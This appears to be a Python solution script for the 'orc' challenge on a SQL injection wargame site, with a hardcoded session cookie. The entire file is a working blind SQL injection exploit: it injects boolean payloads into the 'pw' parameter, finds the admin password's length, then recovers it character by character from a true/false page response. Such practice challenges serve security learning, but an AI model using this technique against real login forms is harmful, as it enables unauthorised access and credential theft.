import requests
import string

url = 'https://los.rubiya.kr/chall/orc_60e5b360f95c1f9688e4f3a86c5dd494.php'

charset = string.digits + string.ascii_letters

def req(pw):
    res = requests.get(url, params={ 'pw': pw }, cookies={ 'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h' })

    return res.text

def leak(payload):
    resp = req(f"' or id='admin' and {payload}")

    return "hello admin" in resp.lower()

length = 1

while True:
    print("Trying:", length)
    
    if leak(f'length(pw)={length} #'):
        print("Length:", length)
        break

    length += 1

password = ''

for _ in range(length):
    for char in charset:
        print("Trying:", char, '|', password)
  
        if leak(f"binary pw like '{password}{char}%' #"):
            password += char
            break

print("Password:", password)

print(req(password))